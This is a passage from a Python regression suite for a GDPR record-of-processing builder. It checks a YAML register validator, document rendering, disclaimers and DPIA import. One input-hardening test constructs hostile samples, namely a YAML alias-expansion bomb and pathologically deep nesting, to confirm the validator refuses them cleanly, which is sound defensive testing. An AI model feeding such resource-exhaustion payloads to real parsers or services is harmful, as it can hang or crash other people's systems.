#!/usr/bin/env python3
"""run_regression.py — regression suite for ropa-builder.

Each case mutates the known-good example register and asserts the validator's
exit code (and, for the happy path, a full build with OOXML validation).
Run from the skill root:  python3 scripts/run_regression.py
"""

import copy
import datetime
import json
import subprocess
import sys
import tempfile
from pathlib import Path

import yaml

ROOT = Path(__file__).resolve().parent.parent
EXAMPLE = ROOT / "references" / "example-register.yaml"
SEEDS = ROOT / "references" / "seed-library" / "seeds.yaml"
VALIDATE = ROOT / "scripts" / "validate_register.py"
BUILD = ROOT / "scripts" / "build_ropa.py"
IMPORT = ROOT / "scripts" / "import_dpia.py"
IMPORT_XLSX = ROOT / "scripts" / "import_xlsx.py"
EXPORT = ROOT / "scripts" / "export_ropa.py"


def base():
    return yaml.safe_load(EXAMPLE.read_text())


def m_missing_retention(reg):
    del reg["activities"][0]["retention"]


def m_vague_retention(reg):
    reg["activities"][0]["retention"] = {"limit": "as long as necessary"}


def m_third_country_no_transfer(reg):
    reg["activities"][0]["transfers"] = "none"  # recipient stays third_country: true


def m_art9_no_basis(reg):
    reg["activities"][0]["data_categories"].append(
        {"name": "Occupational health data", "special_category": "art9"}
    )
    reg["activities"][0].pop("special_category_basis", None)


def m_processor_missing_controllers(reg):
    del reg["activities"][1]["controllers"]


def m_unknown_gap(reg):
    reg["activities"][0]["toms"] = "unknown"


def m_bad_mechanism(reg):
    reg["activities"][0]["transfers"][0]["mechanism"] = "handshake"


def m_dup_id(reg):
    reg["activities"][1]["id"] = reg["activities"][0]["id"]


def m_bad_schema_version(reg):
    reg["schema_version"] = 99


def m_missing_dpo_key(reg):
    del reg["entity"]["dpo"]


def m_blank_dpo(reg):
    reg["entity"]["dpo"] = ""


def m_bool_representative(reg):
    reg["entity"]["representative"] = False  # YAML `no` — the Norway problem


def m_int_id(reg):
    reg["activities"][0]["id"] = 1


def m_list_schema_version(reg):
    reg["schema_version"] = [1]


def m_list_role(reg):
    reg["activities"][0]["role"] = ["controller"]


def m_list_status(reg):
    reg["activities"][0]["status"] = ["active"]


def m_list_jurisdiction(reg):
    reg["jurisdictions"] = [["eu-gdpr"]]


def m_recipients_string(reg):
    reg["activities"][0]["recipients"] = "just a string"


def m_control_char(reg):
    reg["activities"][0]["toms"] = "encryption\x0bat rest"


def m_date_key(reg):
    reg["activities"][0]["retention"] = {
        "limit": "6 months", "criteria": "x", datetime.date(2024, 1, 1): "y"}


def m_joint_without_joint_controllers(reg):
    reg["activities"][0]["role"] = "joint"


def m_uncovered_jurisdiction(reg):
    reg["jurisdictions"] = ["eu-gdpr", "us-co"]  # no RoPA module for us-co


def m_overlay_jurisdictions(reg):
    reg["jurisdictions"] = ["eu-gdpr", "br-lgpd", "ch-fadp"]


def m_art49_mechanism(reg):
    reg["activities"][0]["transfers"][0]["mechanism"] = "art49-contract"


def m_nonstring_entity_name(reg):
    reg["entity"]["name"] = ["Example", "GRC"]


def m_transfers_nonlist(reg):
    reg["activities"][0]["recipients"] = [{"name": "Hiring managers and HR (internal)"}]
    reg["activities"][0]["transfers"] = "yes - see DPA"


def m_field_provenance_nonmapping(reg):
    reg["activities"][0]["field_provenance"] = "stated"


def m_concrete_limit_vague_wording(reg):
    reg["activities"][0]["retention"] = {
        "limit": "7 years after contract end, as necessary to satisfy tax-law record duties"
    }


def m_mechanism_list(reg):
    reg["activities"][0]["transfers"][0]["mechanism"] = ["sccs", "uk-addendum"]


def m_mechanism_list_bad_element(reg):
    reg["activities"][0]["transfers"][0]["mechanism"] = ["sccs", "handshake"]


def m_transfer_recipient_bad_type(reg):
    reg["activities"][0]["transfers"][0]["recipient"] = 42


def _add_vendor(reg):
    reg["vendors"] = {"ats-saas": {
        "name": "Applicant-tracking SaaS provider (processor)", "third_country": True,
    }}
    reg["activities"][0]["recipients"][0] = {"vendor": "ats-saas"}


def m_vendor_reference(reg):
    _add_vendor(reg)


def m_vendor_dangling(reg):
    _add_vendor(reg)
    reg["activities"][0]["recipients"][0] = {"vendor": "nope"}


def m_vendor_local_override(reg):
    _add_vendor(reg)
    reg["activities"][0]["recipients"][0]["third_country"] = False


def m_vendor_missing_third_country(reg):
    _add_vendor(reg)
    del reg["vendors"]["ats-saas"]["third_country"]


def m_transfer_link_dangling(reg):
    reg["activities"][0]["transfers"][0]["recipient"] = "Typo Vendor"


def m_review_bad_date(reg):
    reg["activities"][0]["last_reviewed"] = "January 2026"


def m_concepts_valid(reg):
    reg["activities"][0]["concepts"] = {
        "purposes": ["dpv:PersonnelHiring",
                     "https://w3id.org/dpv#HumanResourceManagement"],
        "data_subjects": ["dpv:JobApplicant"],
        "lawful_basis": ["eu-gdpr:A6-1-b", "eu-gdpr:A6-1-c"],
    }


def m_concepts_unknown_concept(reg):
    reg["activities"][0]["concepts"] = {"purposes": ["dpv:NotARealConceptXyz"]}


def m_concepts_cross_family(reg):
    reg["activities"][0]["concepts"] = {"purposes": ["eu-gdpr:A6-1-b"]}


def m_concepts_uncovered_namespace(reg):
    reg["activities"][0]["concepts"] = {
        "data_categories": ["https://w3id.org/dpv/tech#Thing"]}


def m_concepts_nonlist(reg):
    reg["activities"][0]["concepts"] = {"purposes": "dpv:PersonnelHiring"}


def m_concepts_other_category(reg):
    # dpv:StorageDeletion sits outside the seven families ("other") — a
    # counsel-side warning, never an error.
    reg["activities"][0]["concepts"] = {"toms": ["dpv:StorageDeletion"]}


def m_review_due_past(reg):
    reg["activities"][0]["review_due"] = "2020-01-01"


CASES = [
    # (name, mutation or None, extra validator args, expected exit)
    ("happy-path", None, [], 0),
    ("missing-retention", m_missing_retention, [], 1),
    ("vague-retention-no-criteria", m_vague_retention, [], 3),
    ("third-country-recipient-no-transfer", m_third_country_no_transfer, [], 3),
    ("art9-without-basis", m_art9_no_basis, [], 1),
    ("processor-missing-controllers", m_processor_missing_controllers, [], 1),
    ("unknown-is-a-gap-not-an-error", m_unknown_gap, [], 0),
    ("unknown-fails-strict", m_unknown_gap, ["--strict"], 1),
    ("invalid-transfer-mechanism", m_bad_mechanism, [], 1),
    ("duplicate-activity-id", m_dup_id, [], 1),
    ("unsupported-schema-version", m_bad_schema_version, [], 1),
    ("dpo-key-must-be-present", m_missing_dpo_key, [], 1),
    ("joint-without-joint-controllers", m_joint_without_joint_controllers, [], 1),
    ("uncovered-jurisdiction-rejected", m_uncovered_jurisdiction, [], 1),
    ("overlay-jurisdictions-accepted", m_overlay_jurisdictions, [], 0),
    ("art49-derogation-warns-not-errors", m_art49_mechanism, [], 0),
    ("nonstring-entity-name-rejected", m_nonstring_entity_name, [], 1),
    ("transfers-nonlist-rejected-cleanly", m_transfers_nonlist, [], 1),
    ("field-provenance-nonmapping-rejected-cleanly", m_field_provenance_nonmapping, [], 1),
    ("concrete-limit-with-vague-wording-passes", m_concrete_limit_vague_wording, [], 0),
    ("mechanism-list-accepted", m_mechanism_list, [], 0),
    ("mechanism-list-bad-element-rejected", m_mechanism_list_bad_element, [], 1),
    ("transfer-recipient-bad-type-rejected", m_transfer_recipient_bad_type, [], 1),
    ("vendor-registry-reference-resolves", m_vendor_reference, [], 0),
    ("vendor-dangling-reference-rejected", m_vendor_dangling, [], 1),
    ("vendor-ref-local-override-rejected", m_vendor_local_override, [], 1),
    ("vendor-missing-third-country-rejected", m_vendor_missing_third_country, [], 1),
    ("transfer-recipient-dangling-link-rejected", m_transfer_link_dangling, [], 1),
    ("review-date-malformed-rejected", m_review_bad_date, [], 1),
    ("review-due-past-warns-not-errors", m_review_due_past, [], 0),
    ("concepts-valid-tags-accepted", m_concepts_valid, [], 0),
    ("concepts-unknown-concept-rejected", m_concepts_unknown_concept, [], 1),
    ("concepts-cross-family-rejected", m_concepts_cross_family, [], 1),
    ("concepts-uncovered-namespace-rejected", m_concepts_uncovered_namespace, [], 1),
    ("concepts-nonlist-rejected", m_concepts_nonlist, [], 1),
    ("concepts-other-category-warns-not-errors", m_concepts_other_category, [], 0),
    # v0.12.2 hardening: wrong-shape values fail clean (never a traceback),
    # blank/boolean dpo and representative are refused, control characters
    # are caught before the renderers see them.
    ("blank-dpo-rejected", m_blank_dpo, [], 1),
    ("boolean-representative-rejected", m_bool_representative, [], 1),
    ("integer-id-rejected", m_int_id, [], 1),
    ("list-schema-version-rejected-cleanly", m_list_schema_version, [], 1),
    ("list-role-rejected-cleanly", m_list_role, [], 1),
    ("list-status-rejected-cleanly", m_list_status, [], 1),
    ("list-jurisdiction-rejected-cleanly", m_list_jurisdiction, [], 1),
    ("string-recipients-rejected", m_recipients_string, [], 1),
    ("xml-control-char-rejected", m_control_char, [], 1),
    ("non-string-mapping-key-rejected", m_date_key, [], 1),
]

# The message each case is named after. Exit codes alone let a case pass when
# a different error fires, or when the warning it tests is deleted outright.
EXPECT_MSG = {
    "missing-retention": "retention is mandatory for role controller",
    "vague-retention-no-criteria": "states no actual limit",
    "third-country-recipient-no-transfer": "are flagged third_country but transfers is",
    "art9-without-basis": "special_category_basis is missing",
    "processor-missing-controllers": "controllers is mandatory for role processor",
    "unknown-is-a-gap-not-an-error": "GAP (open question): register.activities[0].toms",
    "unknown-fails-strict": "GAP (open question): register.activities[0].toms",
    "invalid-transfer-mechanism": "transfers[0].mechanism must match",
    "duplicate-activity-id": "duplicate id 'hr-recruitment'",
    "unsupported-schema-version": "schema_version must be one of",
    "dpo-key-must-be-present": "entity.dpo must be present",
    "joint-without-joint-controllers": "joint_controllers is mandatory for role joint",
    "uncovered-jurisdiction-rejected": "jurisdiction 'us-co' not covered",
    "overlay-jurisdictions-accepted": "references/jurisdictions/br-lgpd.md",
    "art49-derogation-warns-not-errors": "relies on an Art. 49 derogation",
    "nonstring-entity-name-rejected": "entity.name must be a string",
    "transfers-nonlist-rejected-cleanly": "transfers must be 'none', 'unknown', or a list",
    "field-provenance-nonmapping-rejected-cleanly": "field_provenance must be a mapping",
    "mechanism-list-bad-element-rejected": "transfers[0].mechanism must match",
    "transfer-recipient-bad-type-rejected": "transfers[0].recipient must be a non-empty string",
    "vendor-dangling-reference-rejected": "which is not in the vendors registry",
    "vendor-ref-local-override-rejected": "vendor reference must not carry",
    "vendor-missing-third-country-rejected": "third_country must be true, false",
    "transfer-recipient-dangling-link-rejected": "names no recipients[] entry",
    "review-date-malformed-rejected": "last_reviewed must be a real ISO date",
    "review-due-past-warns-not-errors": "review_due 2020-01-01 is in the past",
    "concepts-unknown-concept-rejected": "is not a DPV 2.1 concept",
    "concepts-cross-family-rejected": "is a legal-basis concept",
    "concepts-uncovered-namespace-rejected": "is outside the vendored DPV modules",
    "concepts-nonlist-rejected": "must be a non-empty list of DPV IRIs",
    "concepts-other-category-warns-not-errors": "is not in the DPV tom family",
    "blank-dpo-rejected": "entity.dpo must be present and non-empty",
    "boolean-representative-rejected": "entity.representative must be a mapping",
    "integer-id-rejected": "id must be a string",
    "list-schema-version-rejected-cleanly": "schema_version must be one of",
    "list-role-rejected-cleanly": "role must be one of",
    "list-status-rejected-cleanly": "status must be one of",
    "list-jurisdiction-rejected-cleanly": "must be a regime code string",
    "string-recipients-rejected": "recipients must be a list",
    "xml-control-char-rejected": "contains a control character",
    "non-string-mapping-key-rejected": "must be a string",
}


def run_case(name, mutation, extra, expected, tmp):
    reg = base()
    if mutation:
        mutation(reg)
    path = tmp / f"{name}.yaml"
    path.write_text(yaml.safe_dump(reg, sort_keys=False))
    proc = subprocess.run(
        [sys.executable, VALIDATE, str(path), *extra], capture_output=True, text=True
    )
    # A malformed register must fail with a clean ERROR line, never an
    # unhandled traceback (which also breaks --json consumers).
    ok = proc.returncode == expected and "Traceback" not in proc.stderr
    msg = EXPECT_MSG.get(name)
    if msg is not None:
        ok = ok and msg in proc.stderr
    elif expected == 0:
        # A case expecting a clean pass with no named message must draw no
        # error, contradiction or warning at all.
        ok = ok and not any(t in proc.stderr for t in ("ERROR", "CONTRADICTION", "WARNING"))
    print(f"{'PASS' if ok else 'FAIL'}  {name}  (exit {proc.returncode}, want {expected})")
    if not ok:
        sys.stderr.write(proc.stderr)
    return ok


def _docx_text(path):
    from docx import Document
    doc = Document(path)
    parts = [p.text for p in doc.paragraphs]
    for t in doc.tables:
        for r in t.rows:
            parts.extend(c.text for c in r.cells)
    return "\n".join(parts)


def run_build(tmp):
    ok = True
    proc = subprocess.run(
        [sys.executable, BUILD, str(EXAMPLE), "--outdir", str(tmp / "out")],
        capture_output=True, text=True,
    )
    # Both records must pass an OOXML check — the full validator where the
    # environment has it, the bundled well-formedness check otherwise
    # (build_ropa never skips; v0.12.3). The label says which one ran.
    fallback = "well-formedness check" in proc.stdout
    both = (
        proc.returncode == 0
        and "Controller" in proc.stdout
        and "Processor" in proc.stdout
        and proc.stdout.count("docx validation passed") == 2
        and "skipping" not in proc.stderr
    )
    label = "build-example-both-records-ooxml-validated"
    if both and fallback:
        label += " (bundled well-formedness check: full validator unavailable here)"
    print(f"{'PASS' if both else 'FAIL'}  {label} (exit {proc.returncode})")
    if not both:
        sys.stderr.write(proc.stdout + proc.stderr)
        ok = False

    # Disclaimer pin: every rendered record self-identifies as an AI-generated
    # draft that is not legal advice — in the body (cover line + adoption block)
    # and in the page footer. Never strip or soften this text.
    from docx import Document as _Document
    records = sorted((tmp / "out").glob("*.docx"))
    disclaimer = len(records) == 2
    for p in records:
        body = _docx_text(p).lower()
        footers = [s.footer.paragraphs[0].text.lower() for s in _Document(p).sections]
        disclaimer = disclaimer and (
            body.count("not legal advice") >= 2
            and "ai-generated draft" in body
            and all("not legal advice" in f for f in footers)
        )
    print(f"{'PASS' if disclaimer else 'FAIL'}  draft-disclaimer-pinned-in-both-records")
    if not disclaimer:
        sys.stderr.write(f"records found: {[p.name for p in records]}\n")
        ok = False

    # Producible-record hygiene: DPIA risk conclusions never render; a register
    # with a full dpia_ref cites file + date only.
    reg = base()
    reg["activities"][0]["dpia_ref"] = {
        "file": "DPIA_X.docx", "date": "2026-07-01", "screen": "mandatory",
        "residual_summary": "one High residual", "art36": True,
    }
    reg["activities"][0]["status"] = "planned"
    reg["activities"][1]["status"] = "retired"
    path = tmp / "hygiene.yaml"
    path.write_text(yaml.safe_dump(reg, sort_keys=False))
    proc = subprocess.run(
        [sys.executable, BUILD, str(path), "--outdir", str(tmp / "out2")],
        capture_output=True, text=True,
    )
    controller = list((tmp / "out2").glob("*Controller*"))
    processor = list((tmp / "out2").glob("*Processor*"))
    text = _docx_text(controller[0]) if controller else ""
    hygiene = (
        proc.returncode == 0
        and controller and not processor          # retired processor entry excluded
        and "DPIA_X.docx (2026-07-01)" in text    # existence-only citation
        and "residual" not in text.lower()        # no risk conclusions leak
        and "mandatory" not in text.lower()
        and "Art. 36" not in text
        and "Planned" in text                     # non-active status still shown
    )
    print(f"{'PASS' if hygiene else 'FAIL'}  render-hygiene-dpia-trim-and-retired-excluded (exit {proc.returncode})")
    if not hygiene:
        sys.stderr.write(proc.stdout + proc.stderr + "\n" + text[:800])
        ok = False

    # EDPB 2/2018: art49 mechanism produces a counsel-side warning in --json,
    # and that warning text never appears in the rendered record.
    import json as _json
    reg = base()
    reg["activities"][0]["transfers"][0]["mechanism"] = "art49-contract"
    path = tmp / "art49.yaml"
    path.write_text(yaml.safe_dump(reg, sort_keys=False))
    proc = subprocess.run(
        [sys.executable, VALIDATE, str(path), "--json"], capture_output=True, text=True
    )
    report = _json.loads(proc.stdout)
    proc2 = subprocess.run(
        [sys.executable, BUILD, str(path), "--outdir", str(tmp / "out49")],
        capture_output=True, text=True,
    )
    rec = list((tmp / "out49").glob("*Controller*"))
    text49 = _docx_text(rec[0]) if rec else ""
    w49 = (
        proc.returncode == 0
        and len(report["warnings"]) == 1
        and "Guidelines 2/2018" in report["warnings"][0]
        and proc2.returncode == 0
        and "WARNING (counsel-side)" in proc2.stderr
        # the warning's counsel-side reasoning never reaches the record...
        and "2/2018" not in text49
        and "restrictively" not in text49.lower()
        and "occasional" not in text49.lower()
        # ...but the mechanism itself is a record fact, rendered humanized
        and "Art. 49 derogation (contract)" in text49
        and "art49-contract" not in text49  # raw slug stays in the YAML
    )
    print(f"{'PASS' if w49 else 'FAIL'}  art49-warning-json-and-never-rendered")
    if not w49:
        sys.stderr.write(proc.stdout + proc2.stderr + text49[:600])
        ok = False

    # Render polish: mechanism slugs humanize to instrument names (no raw slug
    # in the record), a mechanism list joins with "+", the optional transfer
    # recipient link renders inline, and an unknown-mechanism gap humanizes to
    # its destination instead of a list index.
    reg = base()
    reg["activities"][0]["transfers"][0]["mechanism"] = ["sccs", "uk-addendum"]
    reg["activities"][0]["transfers"][0]["recipient"] = "Applicant-tracking SaaS provider (processor)"
    reg["activities"][0]["transfers"].append({"destination": "India", "mechanism": "unknown"})
    path = tmp / "polish.yaml"
    path.write_text(yaml.safe_dump(reg, sort_keys=False, allow_unicode=True))
    proc = subprocess.run(
        [sys.executable, BUILD, str(path), "--outdir", str(tmp / "out5")],
        capture_output=True, text=True,
    )
    rec = list((tmp / "out5").glob("*Controller*"))
    textp = _docx_text(rec[0]) if rec else ""
    polish = (
        proc.returncode == 0
        and "Standard Contractual Clauses (Art. 46(2)(c)) + UK Addendum to the EU SCCs" in textp
        and "(covers: Applicant-tracking SaaS provider (processor))" in textp
        and "mechanism: sccs" not in textp  # old raw-slug format gone
        and "India — mechanism unknown — open question" in textp
        and "transfer to India — mechanism" in textp  # humanized gap path
    )
    print(f"{'PASS' if polish else 'FAIL'}  render-polish-mechanism-labels-recipient-link-gap-paths (exit {proc.returncode})")
    if not polish:
        sys.stderr.write(proc.stdout + proc.stderr + "\n" + textp[:1200])
        ok = False

    # Render polish (v0.8.1/v0.8.2): entity-level gaps humanize to the record's
    # own row labels and recipient gaps to the recipient's name (never raw
    # YAML paths or list indices), an unknown retention limit with stated
    # criteria renders labelled with a ";" separator (no em-dash chain), and
    # a non-active status renders capitalized.
    reg = base()
    reg["entity"]["dpo"] = "unknown"
    reg["activities"][0]["status"] = "planned"
    reg["activities"][0]["retention"] = {
        "limit": "unknown", "criteria": "Employment-claim limitation periods",
    }
    reg["activities"][0]["recipients"][1]["third_country"] = "unknown"
    path = tmp / "polish2.yaml"
    path.write_text(yaml.safe_dump(reg, sort_keys=False, allow_unicode=True))
    proc = subprocess.run(
        [sys.executable, BUILD, str(path), "--outdir", str(tmp / "out6")],
        capture_output=True, text=True,
    )
    rec = list((tmp / "out6").glob("*Controller*"))
    texte = _docx_text(rec[0]) if rec else ""
    entity_polish = (
        proc.returncode == 0
        and "entity: Data Protection Officer" in texte
        and "entity.dpo" not in texte               # raw path stays in the YAML
        and "recipient Hiring managers and HR (internal) — third-country status" in texte
        and "recipients[1]" not in texte            # no list indices in the record
        and "Limit unknown — open question; Criteria: Employment-claim limitation periods" in texte
        and "Planned" in texte
        and "planned" not in texte                  # lowercase raw status gone
    )
    print(f"{'PASS' if entity_polish else 'FAIL'}  render-polish-humanized-gaps-retention-status (exit {proc.returncode})")
    if not entity_polish:
        sys.stderr.write(proc.stdout + proc.stderr + "\n" + texte[:1200])
        ok = False

    # A same-target rebuild states the overwrite instead of silently replacing.
    proc2 = subprocess.run(
        [sys.executable, BUILD, str(path), "--outdir", str(tmp / "out5")],
        capture_output=True, text=True,
    )
    over = proc2.returncode == 0 and "overwriting existing" in proc2.stdout
    print(f"{'PASS' if over else 'FAIL'}  rebuild-notes-overwrite (exit {proc2.returncode})")
    if not over:
        sys.stderr.write(proc2.stdout + proc2.stderr)
        ok = False

    # A relative --outdir must not break OOXML validation: the validator
    # subprocess runs from the validator's own directory, so file paths handed
    # to it must be resolved absolute (regression for the quick-start
    # invocation `--outdir out/`).
    proc = subprocess.run(
        [sys.executable, str(BUILD), str(EXAMPLE), "--outdir", "relout"],
        capture_output=True, text=True, cwd=tmp,
    )
    rel_skipped = (
        "docx validator cannot run" in proc.stderr
        or "docx validator not found" in proc.stderr
    )
    relok = proc.returncode == 0 and (
        rel_skipped or proc.stdout.count("docx validation passed") == 2
    )
    print(f"{'PASS' if relok else 'FAIL'}  relative-outdir-validates (exit {proc.returncode})")
    if not relok:
        sys.stderr.write(proc.stdout + proc.stderr)
        ok = False

    # Size cap: an oversized register is refused before parsing.
    big = tmp / "big.yaml"
    big.write_text("#" + "x" * (5 * 1024 * 1024))
    proc = subprocess.run(
        [sys.executable, VALIDATE, str(big)], capture_output=True, text=True
    )
    cap = proc.returncode == 1 and "refusing to parse" in proc.stderr
    print(f"{'PASS' if cap else 'FAIL'}  oversized-register-refused (exit {proc.returncode}, want 1)")
    if not cap:
        sys.stderr.write(proc.stderr)
        ok = False

    # Input hardening: three classes of hostile/malformed semi-trusted input
    # that the byte-size cap cannot catch must each fail as a clean exit-1
    # error with NO traceback reaching stderr (the alias case previously hung
    # the process; the other two previously crashed with a raw traceback).
    hard_ok = True
    # (a) YAML alias-expansion bomb — a sub-kilobyte file whose nested aliases
    #     fan out exponentially the moment the tree is walked.
    alias = tmp / "alias_bomb.yaml"
    lines = ["schema: 1", "a0: &a0 [x, x, x, x, x, x, x, x]"]
    for i in range(1, 9):
        r = ", ".join([f"*a{i-1}"] * 8)
        lines.append(f"a{i}: &a{i} [{r}]")
    lines.append("top: *a8")
    alias.write_text("\n".join(lines))
    # (b) Pathologically deep nesting — RecursionError territory in the parser.
    deep = tmp / "deep.yaml"
    deep.write_text("schema: 1\nactivities: " + "[" * 4000 + "]" * 4000)
    # (c) Non-UTF-8 register (e.g. a Latin-1 / Windows-1252 export).
    non_utf8 = tmp / "latin1.yaml"
    non_utf8.write_bytes(b"schema: 1\nentity:\n  name: Caf\xe9 Ltd\n")
    for label, path in (("alias-bomb", alias), ("deep-nest", deep),
                        ("non-utf8", non_utf8)):
        proc = subprocess.run(
            [sys.executable, VALIDATE, str(path)], capture_output=True, text=True,
            timeout=20,
        )
        clean = proc.returncode == 1 and "Traceback" not in proc.stderr
        if not clean:
            hard_ok = False
            sys.stderr.write(f"[{label}] exit {proc.returncode}\n{proc.stderr}")
    print(f"{'PASS' if hard_ok else 'FAIL'}  "
          "input-hardening-alias-bomb-deep-nest-non-utf8-refused-cleanly")
    if not hard_ok:
        ok = False

    # --strict render refuses open gaps
    reg = base()
    reg["activities"][0]["toms"] = "unknown"
    path = tmp / "strict.yaml"
    path.write_text(yaml.safe_dump(reg, sort_keys=False))
    proc = subprocess.run(
        [sys.executable, BUILD, str(path), "--outdir", str(tmp / "out3"), "--strict"],
        capture_output=True, text=True,
    )
    strict = proc.returncode == 1 and not list((tmp / "out3").glob("*.docx"))
    print(f"{'PASS' if strict else 'FAIL'}  strict-render-refuses-gaps (exit {proc.returncode}, want 1)")
    if not strict:
        sys.stderr.write(proc.stdout + proc.stderr)
        ok = False
    return ok


def run_seed_checks(tmp):
    """Seed library: every seed instantiates into a valid register (exit 0), and
    the library holds its honesty invariants (assumed provenance, unknown TOMs,
    unique ids, source + citation present)."""
    ok = True
    lib = yaml.safe_load(SEEDS.read_text())
    seeds = lib.get("seeds", [])

    # Check 1 — static lint of the library's invariants.
    problems = []
    seen = set()
    for s in seeds:
        sid = s.get("seed_id", "?")
        act = s.get("activity", {})
        if not s.get("source") or not s.get("citation"):
            problems.append(f"{sid}: missing source/citation")
        if act.get("id") in seen:
            problems.append(f"{sid}: duplicate activity id {act.get('id')!r}")
        seen.add(act.get("id"))
        if act.get("provenance") != "assumed":
            problems.append(f"{sid}: seed provenance must be 'assumed'")
        if "stated" in (act.get("field_provenance") or {}).values():
            problems.append(f"{sid}: seeds must not carry 'stated' field provenance")
        if act.get("toms") != "unknown":
            problems.append(f"{sid}: seed toms must be the explicit value 'unknown'")
    lint = not problems
    print(f"{'PASS' if lint else 'FAIL'}  seed-library-honesty-invariants ({len(seeds)} seeds)")
    if not lint:
        sys.stderr.write("\n".join(problems) + "\n")
        ok = False

    # Check 2 — each seed wrapped in a synthetic entity validates at exit 0.
    reg = {
        "schema_version": 1,
        "jurisdictions": ["eu-gdpr"],
        "entity": {
            "name": "Seed Instantiation Test Entity",
            "contact": "1 Test Way, Dublin, IE — privacy@test.example",
            "representative": "not_required",
            "dpo": "none",
        },
        "activities": [copy.deepcopy(s["activity"]) for s in seeds],
    }
    path = tmp / "seed-instantiation.yaml"
    path.write_text(yaml.safe_dump(reg, sort_keys=False, allow_unicode=True))
    proc = subprocess.run(
        [sys.executable, VALIDATE, str(path)], capture_output=True, text=True
    )
    inst = proc.returncode == 0 and "Traceback" not in proc.stderr
    print(f"{'PASS' if inst else 'FAIL'}  seed-library-instantiates-valid (exit {proc.returncode}, want 0)")
    if not inst:
        sys.stderr.write(proc.stderr)
        ok = False
    return ok


def _manifest(**over):
    """Minimal dpia-generator builder manifest with one High residual."""
    m = {
        "systemName": "BioTime Pro T&A",
        "date": "2026-07-25",
        "jurisdictions": ["eu-gdpr", "uk-gdpr"],
        "art36": True,
        "blocks": [
            {"type": "riskRegister", "rows": [
                {"id": "R1", "risk": "Template exfiltration",
                 "likelihood": "Medium", "severity": "High",
                 "residualLikelihood": "Medium", "residualSeverity": "High"},
                {"id": "R2", "risk": "Function creep",
                 "likelihood": "Medium", "severity": "Medium",
                 "residualLikelihood": "Low", "residualSeverity": "Medium"},
            ]},
        ],
    }
    m.update(over)
    return m


def run_import(tmp):
    """Checks for import_dpia.py: derivation, both gates, refusals."""
    import json as _json
    ok = True

    def check(name, passed, *streams):
        nonlocal ok
        print(f"{'PASS' if passed else 'FAIL'}  {name}")
        if not passed:
            for s in streams:
                sys.stderr.write(s)
            ok = False

    def run(manifest, register_path, *extra):
        mpath = tmp / "manifest.json"
        mpath.write_text(_json.dumps(manifest))
        return subprocess.run(
            [sys.executable, IMPORT, str(mpath), str(register_path), *extra],
            capture_output=True, text=True,
        )

    # Scaffold: derived filename convention, derived art36, computed residual
    # summary; the merged register still validates (unknowns are gaps, not errors).
    out = tmp / "imp-scaffold.yaml"
    proc = run(_manifest(), EXAMPLE, "--activity", "biotime-ta",
               "--role", "controller", "--screen", "mandatory", "--out", str(out))
    entry = {}
    if out.exists():
        entry = next((a for a in yaml.safe_load(out.read_text())["activities"]
                      if a.get("id") == "biotime-ta"), {})
    ref = entry.get("dpia_ref") or {}
    val = subprocess.run([sys.executable, VALIDATE, str(out)],
                         capture_output=True, text=True)
    check("import-scaffold-derives-dpia-ref",
          proc.returncode == 0
          and ref.get("file") == "DPIA_BioTime_Pro_T_A_2026-07-25.docx"
          and ref.get("art36") is True
          and "1 High (R1)" in ref.get("residual_summary", "")
          and entry.get("provenance") == "imported:dpia"
          and entry.get("purposes") == "unknown"
          and val.returncode == 0
          and "Traceback" not in proc.stderr,
          proc.stdout, proc.stderr, val.stderr)

    # Post-mitigation scores below High on every High residual derive the
    # tri-state "conditional" answer, mirroring the DPIA builder.
    m = _manifest(art36="conditional")
    m["blocks"][0]["rows"][0]["mitigatedLikelihood"] = "Low"
    m["blocks"][0]["rows"][0]["mitigatedSeverity"] = "Medium"
    out = tmp / "imp-cond.yaml"
    proc = run(m, EXAMPLE, "--activity", "biotime-ta",
               "--role", "controller", "--out", str(out))
    ref = {}
    if out.exists():
        ref = next((a for a in yaml.safe_load(out.read_text())["activities"]
                    if a.get("id") == "biotime-ta"), {}).get("dpia_ref") or {}
    check("import-conditional-art36-derived",
          proc.returncode == 0 and ref.get("art36") == "conditional"
          and "conditional Art. 36 pathway" in ref.get("residual_summary", ""),
          proc.stdout, proc.stderr)

    # A register whose existing entry disagrees stops the import (exit 3,
    # nothing written) unless --prefer names the governing source.
    drift = yaml.safe_load(EXAMPLE.read_text())
    drift["activities"][0]["dpia_ref"] = {"date": "2026-01-01", "art36": False}
    dpath = tmp / "imp-drift.yaml"
    dpath.write_text(yaml.safe_dump(drift, sort_keys=False))
    out = tmp / "imp-conflict.yaml"
    proc = run(_manifest(), dpath, "--activity", "hr-recruitment", "--out", str(out))
    check("import-conflict-gate-stops-exit-3",
          proc.returncode == 3 and not out.exists()
          and "CONFLICT" in proc.stderr and "Traceback" not in proc.stderr,
          proc.stdout, proc.stderr)

    proc = run(_manifest(), dpath, "--activity", "hr-recruitment",
               "--out", str(out), "--prefer", "manifest")
    ref = {}
    if out.exists():
        ref = next((a for a in yaml.safe_load(out.read_text())["activities"]
                    if a.get("id") == "hr-recruitment"), {}).get("dpia_ref") or {}
    check("import-prefer-manifest-resolves",
          proc.returncode == 0 and ref.get("art36") is True
          and ref.get("date") == "2026-07-25" and "resolved:" in proc.stdout,
          proc.stdout, proc.stderr)

    # --check is the read-only coherence gate: the register contradicting the
    # DPIA on the same activity is exit 3, matching values exit 0.
    proc = run(_manifest(), dpath, "--activity", "hr-recruitment", "--check")
    proc2 = run(_manifest(), out, "--activity", "hr-recruitment", "--check")
    check("import-check-contradiction-exit-3-coherent-exit-0",
          proc.returncode == 3 and "CONTRADICTION" in proc.stderr
          and proc2.returncode == 0,
          proc.stderr, proc2.stdout, proc2.stderr)

    # A manifest declaring a conclusion its own risk register contradicts is
    # internally incoherent — refuse to import from it.
    proc = run(_manifest(art36=False), EXAMPLE, "--activity", "x",
               "--role", "controller", "--out", str(tmp / "imp-bad.yaml"))
    check("import-incoherent-manifest-declaration-rejected",
          proc.returncode == 3 and "contradicts" in proc.stderr
          and not (tmp / "imp-bad.yaml").exists(),
          proc.stdout, proc.stderr)

    # Never mutate the user's register in place.
    reg_copy = tmp / "imp-inplace.yaml"
    reg_copy.write_text(EXAMPLE.read_text())
    before = reg_copy.read_text()
    proc = run(_manifest(), reg_copy, "--activity", "x",
               "--role", "controller", "--out", str(reg_copy))
    check("import-refuses-in-place-write",
          proc.returncode == 1 and reg_copy.read_text() == before,
          proc.stdout, proc.stderr)

    # DPIA regimes the register does not declare surface as a counsel-side
    # warning in the --json report.
    proc = run(_manifest(jurisdictions=["eu-gdpr", "us-co"]), EXAMPLE,
               "--activity", "biotime-ta", "--role", "controller",
